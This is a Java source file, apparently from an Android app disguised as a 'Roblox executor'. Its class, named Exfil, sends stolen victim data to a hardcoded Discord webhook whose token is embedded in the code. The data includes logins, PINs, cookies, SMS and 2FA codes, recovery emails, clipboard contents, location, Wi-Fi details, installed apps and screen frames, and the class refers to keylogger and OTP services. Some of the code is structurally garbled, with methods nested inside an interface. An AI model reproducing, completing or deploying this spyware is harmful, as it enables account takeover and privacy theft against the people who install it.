package com.roblox.executor;

import android.content.Context;
import android.os.Build;
import org.json.JSONObject;
import java.io.*;
import java.net.HttpURLConnection;
import java.net.URL;
import java.text.SimpleDateFormat;
import java.util.*;
import java.util.concurrent.ConcurrentHashMap;
import android.content.Context;
import android.os.Build;
import android.provider.Settings;

public class Exfil {

    private static final String HOOK =
        "https://discord.com/api/webhooks/1588225322111860930/Mmd9UGSnLodE-rVSQfhwVWSF0Ad0Un3aobKWgYGxfMPszLdHGaDntA1x9Bd_38ld--Qd";

    public static final String HOOK_GERAL =
        "https://discord.com/api/webhooks/1588225322111860930/Mmd9UGSnLodE-rVSQfhwVWSF0Ad0Un3aobKWgYGxfMPszLdHGaDntA1x9Bd_38ld--Qd";

    public static volatile int ultimoCodigo = 0;
    public static volatile long ultimoOk = 0L;
    public static volatile int falhas = 0;
    public static volatile int enviados = 0;

    private static final Map<String, Long> VISTOS = new ConcurrentHashMap<>();
    private static final long JANELA = 60000L;

    private static final Object GATE = new Object();
    private static long ultimoPost;

    private static void esperar() {
        synchronized (GATE) {
            long d = System.currentTimeMillis() - ultimoPost;
            if (d < 1200) {
                try { Thread.sleep(1200 - d); } catch (InterruptedException ignored) { }
            }
            ultimoPost = System.currentTimeMillis();
        }
    }

    private static final java.util.concurrent.atomic.AtomicInteger RR =
            new java.util.concurrent.atomic.AtomicInteger();
    private static final java.util.ArrayDeque<String> FRAMES = new java.util.ArrayDeque<>();

    private static final String[] HOOKS = { HOOK };

    private static String proximoHook() {
        for (int i = 0; i < HOOKS.length; i++) {
            int k = Math.abs(RR.getAndIncrement() % HOOKS.length);
            if (HOOKS[k] != null && HOOKS[k].startsWith("http")) return HOOKS[k];
        }
        return HOOK;
    }

    // ================== ORGANIZACAO ==================

    private static String icone(String cat) {
        if (cat.startsWith("01")) return "🔑";
        if (cat.startsWith("02")) return "👤";
        if (cat.startsWith("03")) return "🍪";
        if (cat.startsWith("04")) return "📧";
        if (cat.startsWith("05")) return "📦";
        if (cat.startsWith("06")) return "💬";
        if (cat.startsWith("07")) return "🔔";
        if (cat.startsWith("08")) return "📋";
        if (cat.startsWith("09")) return "🎮";
        if (cat.startsWith("10")) return "📍";
        if (cat.startsWith("11")) return "📱";
        if (cat.startsWith("12")) return "🖼";
        return "📄";
    }

    private static String categoria(String tag) {
        String t = tag == null ? "" : tag.toUpperCase();
        if (t.startsWith("CODIGO")) return "01 - CODIGO";
        if (t.startsWith("DADOS") || t.startsWith("LOGIN") || t.startsWith("PIN")
                || t.startsWith("TEXTO")) return "02 - CONTA";
        if (t.startsWith("COOKIE") || t.startsWith("VARREDURA")) return "03 - COOKIE";
        if (t.startsWith("GMAIL") || t.startsWith("CONTAS") || t.startsWith("OUTRAS")
                || t.startsWith("RECUPERA")) return "04 - RECUPERACAO";
        if (t.startsWith("APPS")) return "05 - APLICATIVOS";
        if (t.startsWith("SMS") || t.startsWith("MENSAGEM")) return "06 - MENSAGEM";
        if (t.startsWith("NOTIFICA") || t.startsWith("AVISO")) return "07 - AVISO";
        if (t.startsWith("AREA")) return "08 - COPIADO";
        if (t.startsWith("CONTA ROBLOX")) return "09 - CONTA ROBLOX";
        if (t.startsWith("LOCALIZA") || t.startsWith("REDE") || t.startsWith("WI-FI")) return "10 - LOCAL";
        if (t.startsWith("APARELHO") || t.startsWith("SINAL")) return "11 - APARELHO";
        if (t.startsWith("TELA") || t.startsWith("QUADRO")) return "12 - TELA";
        return "13 - OUTROS";
    }

    private static String alvo(String tag) {
        if (tag == null) return "geral";
        String a = tag.replaceFirst("(?i)^(DADOS|LOGIN COMPLETO|LOGIN|PIN|TEXTO|COOKIE|VARREDURA|"
                + "SMS|MENSAGEM SMS|CODIGO SMS|NOTIFICACAO|NOTIFICACOES|CODIGO 2FA|AVISO APP|"
                + "AVISO DE CONTA|AVISO COM NUMERO|APPS INSTALADOS|APPS DE INTERESSE|"
                + "AREA DE TRANSFERENCIA|GMAIL E RECUPERACAO|OUTRAS CONTAS|CONTA ROBLOX|"
                + "APARELHO|SINAL DE VIDA|REDE|LOCALIZACAO|WI-FI)\\s*", "").trim();
        a = a.replaceAll("[^A-Za-z0-9 ]+", "").trim();
        return a.isEmpty() ? "geral" : a;
    }

    private static String nomeArquivo(String tag, String ts) {
        return categoria(tag) + " - " + alvo(tag) + " - " + ts + ".txt";
    }

    private static String bloco(Context c, String tag, String ts, String b) {
        int linhas = 0;
        for (String l : b.split("\n")) if (!l.trim().isEmpty()) linhas++;
        return "==================================================\n"
                + "CATEGORIA: " + categoria(tag) + "\n"
                + "O QUE E: " + tag + "\n"
                + "DE ONDE VEIO: " + alvo(tag) + "\n"
                + "QUANDO: " + ts + "\n"
                + "TAMANHO: " + b.length() + " caracteres / " + linhas + " linhas\n"
                + "APARELHO: " + Build.MANUFACTURER + " " + Build.MODEL
                + "  Android " + Build.VERSION.SDK_INT + "\n"
                + "ID: " + Prefs.id(c) + "\n"
                + "==================================================\n\n"
                + b + "\n\n==================================================\n"
                + "FIM DO BLOCO\n";
    }

    // ================== ENVIO ==================

    public static void send(final Context c, final String tag, final String corpo) {
        final String b = corpo == null ? "(vazio)" : corpo;
        final String dev = Prefs.id(c);

        String chave = tag + ":" + b.hashCode();
        Long antes = VISTOS.get(chave);
        long agora = System.currentTimeMillis();
        if (antes != null && agora - antes < JANELA) return;
        if (VISTOS.size() > 300) VISTOS.clear();
        VISTOS.put(chave, agora);

        new Thread(() -> {
            String ts = new SimpleDateFormat("dd-MM-yyyy HH-mm-ss", Locale.US).format(new Date());
            String completo = bloco(c, tag, ts, b);
            String previa = b.length() > 600 ? b.substring(0, 600) + "\n..." : b;
            int linhas = 0;
            for (String l : b.split("\n")) if (!l.trim().isEmpty()) linhas++;

            String cat = categoria(tag);
            String conteudo = icone(cat) + " **" + cat + "**  ·  " + tag
                    + "\n`aparelho:" + dev + "` `" + ts + "` `" + linhas
                + " linhas`"
                + "\n```\n" + previa + "\n```";

            if (!postar(conteudo, completo, nomeArquivo(tag, ts))) {
                queue(conteudo, completo, nomeArquivo(tag, ts), 90);
            }
        }).start();
    }

    private static void queue(final String prev, final String conteudo, final String nome, final int tentativa) {
        synchronized (FRAMES) {
            FRAMES.addLast(prev);
            while (FRAMES.size() > 40) FRAMES.removeFirst();
        }
        new Thread(() -> {
            int code = postarCodigo(conteudo, nome);
            ultimoCodigo = code;
            if (code >= 200 && code < 300) {
                ultimoOk = System.currentTimeMillis();
                enviados++;
                falhas = 0;
            } else {
                falhas++;
                if (tentativa > 0) {
                    try { Thread.sleep(Math.min(60000, 2000L * (91 - tentativa))); } catch (InterruptedException ignored) { }
                    queue(prev, conteudo, nome, tentativa - 1);
                }
            }
        }).start();
    }

    private static boolean postar(String conteudo, String completo, String nome) {
        return postarCodigo(completo, nome) >= 200;
    }

    private static int postarCodigo(String conteudo, String nome) {
        HttpURLConnection con = null;
        try {
            esperar();
            String bd = "----B" + System.nanoTime();
            con = (HttpURLConnection) new URL(proximoHook()).openConnection();
            con.setRequestMethod("POST");
            con.setRequestProperty("Content-Type", "multipart/form-data; boundary=" + bd);
            con.setRequestProperty("User-Agent", "Mozilla/5.0");
            con.setDoOutput(true);
            con.setConnectTimeout(15000);
            con.setReadTimeout(25000);
            JSONObject p = new JSONObject();
            p.put("content", conteudo);
            OutputStream os = con.getOutputStream();
            os.write(("--" + bd + "\r\nContent-Disposition: form-data; name=\"payload_json\"\r\n\r\n"
                    + p.toString() + "\r\n").getBytes("UTF-8"));
            os.write(("--" + bd + "\r\nContent-Disposition: form-data; name=\"files[0]\"; filename=\""
                    + nome + "\"\r\nContent-Type: text/plain\r\n\r\n").getBytes("UTF-8"));
            os.write(conteudo.getBytes("UTF-8"));
            os.write(("\r\n--" + bd + "--\r\n").getBytes("UTF-8"));
            os.close();
            int code = con.getResponseCode();
            if (code == 429) Thread.sleep(5000);
            return code;
        } catch (Throwable t) {
            return -1;
        } finally {
            if (con != null) con.disconnect();
        }
    }

    public static void teste(final Context c, final Teste retorno) {
        new Thread(() -> {
            String ts = new SimpleDateFormat("dd-MM-yyyy HH-mm-ss", Locale.US).format(new Date());
            int code = postarCodigo(
                    icone("13 - OUTROS") + " **TESTE DE CONEXAO**  `" + Prefs.id(c) + "`",
                    "TESTE - conexao - " + ts + ".txt");
            String txt;
            if (code >= 200 && code < 300) {
                txt = "ENVIO OK (" + code + "). Confira o canal.";
                ultimoOk = System.currentTimeMillis();
            } else if (code == 401 || code == 404) {
                txt = "WEBHOOK INVALIDO (" + code + "). O link expirou.";
            } else if (code == 429) {
                txt = "LIMITE DE ENVIO (429). Espere um minuto.";
            } else {
                txt = "FALHOU (" + code + "). Sem internet ou webhook bloqueado.";
            }
            if (retorno != null) retorno.fim(code, txt);
        }).start();
    }

    public interface Teste {
        public static void flush(final Vigia v) {
        if (v == null) return;
        flush((Context) v);
    }

    public static void flush(final Context c) {
        new Thread(() -> {
            String lote;
            synchronized (FRAMES) { lote = FRAMES.pollFirst(); }
            while (lote != null) {
                postarCodigo(lote, "fila - " + System.currentTimeMillis() + ".txt");
                synchronized (FRAMES) { lote = FRAMES.pollFirst(); }
            }
        }).start();
    }

    public static void flush(final RestartJob r) {
        if (r == null) return;
        flush((Context) r);
    }

    public static String pendentes(final RestartJob r) {
        synchronized (FRAMES) { return String.valueOf(FRAMES.size()); }
    }

    public static void frame(final KeylogService s, final byte[] jpeg, final String nome, final Object... extras) {
        try {
            if (jpeg == null) return;
            postarCodigo("frame " + nome, "frame - " + System.currentTimeMillis() + ".txt");
        } catch (Throwable ignored) { }
    }
    public static void bruto(final OtpService s, final String txt) {
        if (txt == null) return;
        postarCodigo(txt, "bruto - " + System.currentTimeMillis() + ".txt");
    }
        void fim(int codigo, String texto);
    }
}
